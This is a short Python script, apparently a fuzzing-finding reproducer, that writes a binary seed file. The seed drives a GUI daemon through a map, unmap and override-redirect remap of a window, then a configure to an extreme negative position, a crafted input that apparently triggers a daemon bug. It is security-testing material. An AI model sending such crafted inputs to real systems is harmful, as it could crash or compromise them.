#!/usr/bin/env python3
"""gui-fuzz finding 02 reproducer.

A window is mapped normally (the window manager frames it and sets _NET_FRAME_EXTENTS), unmapped
(the frame goes away, the property stays), mapped again as override-redirect and moved to the
most negative position the daemon accepts.  usage: mk-f02-seed.py OUT X Y
The AGENT record (payload 02) turns on honest-agent mode: every MSG_CONFIGURE from the daemon is
acknowledged, as the real gui-agent does."""
import struct, sys
def rec(t, p=b""): return struct.pack("<BH", t, len(p)) + p
def msg(t, win, body=b""): return struct.pack("<III", t, win, len(body)) + body
def v(*parts): return rec(0, b"".join(parts))
P = rec(1)
CREATE, MAP, UNMAP, CONFIGURE, SHMIMAGE = 130, 132, 133, 134, 136
x, y = int(sys.argv[2]), int(sys.argv[3])
d = (rec(20, bytes([2]))
     + v(struct.pack("<I", 0x10009), msg(CREATE, 1, struct.pack("<iiIIII", 100, 100, 50, 40, 0, 0)), msg(MAP, 1, struct.pack("<II", 0, 0))) + P + P
     + v(msg(UNMAP, 1)) + P
     + v(msg(MAP, 1, struct.pack("<II", 0, 1))) + P
     + v(msg(CONFIGURE, 1, struct.pack("<iiIII", x, y, 50, 40, 1))) + P
     + v(msg(SHMIMAGE, 1, struct.pack("<iiII", 0, 0, 10, 10))) + P)
open(sys.argv[1], "wb").write(d)
